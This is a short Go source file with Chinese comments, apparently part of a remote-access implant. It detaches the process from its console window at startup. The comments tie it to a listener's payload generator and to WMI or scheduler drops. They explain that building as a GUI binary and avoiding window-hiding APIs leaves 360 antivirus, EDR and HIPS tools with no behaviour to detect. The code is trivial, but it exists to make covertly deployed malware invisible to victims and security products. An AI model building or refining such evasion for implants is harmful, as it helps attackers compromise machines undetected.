//go:build windows

package main

// 控制台窗口处理（无黑窗）。
//
// 默认构建由监听器的载荷生成器加 `-H=windowsgui`，把 PE 子系统设成 GUI：
// 双击 / WMI 投放 / 调度器执行时系统根本不会创建控制台窗口。这是最干净的
// “无黑窗”方案——运行期没有任何“隐藏窗口”的 API 调用，360/EDR 没有可判定的
// 行为特征。
//
// 下面的兜底只覆盖少数边缘场景（操作员手工编了控制台调试版、或第三方启动器
// 强制分配了控制台）：只调用 GetConsoleWindow + FreeConsole（GUI 程序启动时
// 脱离控制台的常规做法），不碰 ShowWindow / EnumWindows / SetWindowPos 这类
// HIPS 高危的窗口隐藏手法。GUI 子系统下 GetConsoleWindow 返回 0，直接空转。

import (
	"os"
	"syscall"
)

var (
	consoleKernel32    = syscall.NewLazyDLL("kernel32.dll")
	consoleGetWindow   = consoleKernel32.NewProc("GetConsoleWindow")
	consoleFreeConsole = consoleKernel32.NewProc("FreeConsole")
)

// hideConsoleWindow 在进程启动最早期调用：当前进程若挂着控制台窗口就脱离它。
//
// 本地调试控制台构建时设置 XT_KEEP_CONSOLE=1 可保留控制台。
func hideConsoleWindow() {
	if os.Getenv("XT_KEEP_CONSOLE") == "1" {
		return
	}
	hwnd, _, _ := consoleGetWindow.Call()
	if hwnd == 0 {
		return
	}
	consoleFreeConsole.Call()
}
